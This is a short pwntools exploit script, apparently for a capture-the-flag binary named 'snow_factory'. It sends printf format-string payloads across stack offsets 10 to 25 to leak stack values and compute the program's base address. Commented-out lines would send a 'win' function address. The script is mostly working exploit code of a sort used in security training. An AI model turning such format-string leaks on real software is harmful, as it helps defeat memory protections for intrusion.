from pwn import *

elf = ELF("./snow_factory", checksec=False)

context.binary = elf
context.log_level = "warn"

for i in range(10,26):
    p = elf.process()
    # Get it to leak the top element from stack
    p.recvuntil(b"name: ")
    p.sendline(f"%{i}$016lx".encode())
    p.recvuntil(b"Hello ")
    leak = p.recvuntil(b"\n").decode().strip().lstrip("AB")
    print(leak)

    if i == 25:
        base = int(leak, 16) - 0x12ed # Next opcode after call to puts in main
        print(hex(base))
        # p.recvuntil(b"in: ")
        # p.sendline(f"140".encode())
        # p.recvuntil(b"in: ")
        # p.sendline(f"{elf.symbols['win']}".encode())
        # print(p.recvall().decode())

    p.close()